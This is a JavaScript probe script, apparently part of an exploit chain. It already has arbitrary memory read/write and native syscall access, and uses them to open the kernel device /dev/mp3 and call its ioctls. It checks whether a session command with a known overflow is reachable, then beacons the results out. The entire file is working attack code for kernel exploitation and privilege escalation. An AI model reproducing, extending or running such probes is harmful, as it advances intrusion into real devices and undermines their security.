// probe340 — /dev/mp3 reachability and command enablement.
// Gate: mp3 open = DAT_83e2f020==1 (almost surely) && (cap62 || app category in
// {0x2000100, 0x10000xxxx}); ioctls additionally need DAT_83e2eff8==1.
// R0: open /dev/mp3 (O_RDWR)
// R1: ioctl 0x400cb400 (safe 12-byte query, no extra enable required)
// R2: ioctl 0xc010b402 (open_session) with a BENIGN descriptor:
//       arg[0] = pointer to a 0x40 descriptor
//       desc+0x18 = src (0x100 bytes of zero), desc+0x20 = orig = 0x100
//     alloc_sz = 0x4000, copyin 0x100 -> no overflow. If this returns 0 (or any
//     non-EPERM error), the command is live and the overflow is available.
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
let P = 0, q = 0, desc = 0, src = 0, arg = 0;
let mfd = -1, qr = -2, qe = -9, q0 = 0, q4 = 0, q8 = 0;
let sr = -2, se = -9, err = -9;
function poc_prepare() {
  const s = '/dev/mp3'; P = malloc(24);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i));
  write8(P + s.length, 0);
  q = malloc(0x10); desc = malloc(0x40); src = malloc(0x100); arg = malloc(8);
  for (let i = 0; i < 0x10; i++) write8(q + i, 0);
  for (let i = 0; i < 0x40; i++) write8(desc + i, 0);
  for (let i = 0; i < 0x100; i++) write8(src + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open_mp3' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [{ rax: 54, address: t.syscall_wrapper, args: [mfd, 0x400cb400, q], tag: 'query' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  // R2: benign open_session
  write32(desc + 0x18, src & 0xffffffff);
  write32(desc + 0x1c, Math.floor(src / 4294967296) & 0xffffffff);
  write32(desc + 0x20, 0x100);
  write32(arg, desc & 0xffffffff);
  write32(arg + 4, Math.floor(desc / 4294967296) & 0xffffffff);
  return [{ rax: 54, address: t.syscall_wrapper, args: [mfd, 0xc010b402, arg], tag: 'session' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { if (v[1] !== null) mfd = Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) {
    if (v[1] !== null) qr = Number(BigInt.asIntN(64, v[1]));
    try {
      qe = read_uint32(read_memory(Number(BigInt.asIntN(64, v[2])), 4, 'e'), 0);
      q0 = read_uint32(read_memory(q, 4, 'q'), 0);
      q4 = read_uint32(read_memory(q + 4, 4, 'q'), 0);
      q8 = read_uint32(read_memory(q + 8, 4, 'q'), 0);
    } catch (x) {}
    return false;
  }
  if (v[1] !== null) sr = Number(BigInt.asIntN(64, v[1]));
  try { se = read_uint32(read_memory(Number(BigInt.asIntN(64, v[2])), 4, 'e'), 0); } catch (x) { se = -2; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P340', `mp3fd=${mfd}|query=0x${(qr>>>0).toString(16)}/e${qe}/[${h(q0)},${h(q4)},${h(q8)}]|session=0x${(sr>>>0).toString(16)}/e${se}`);
}
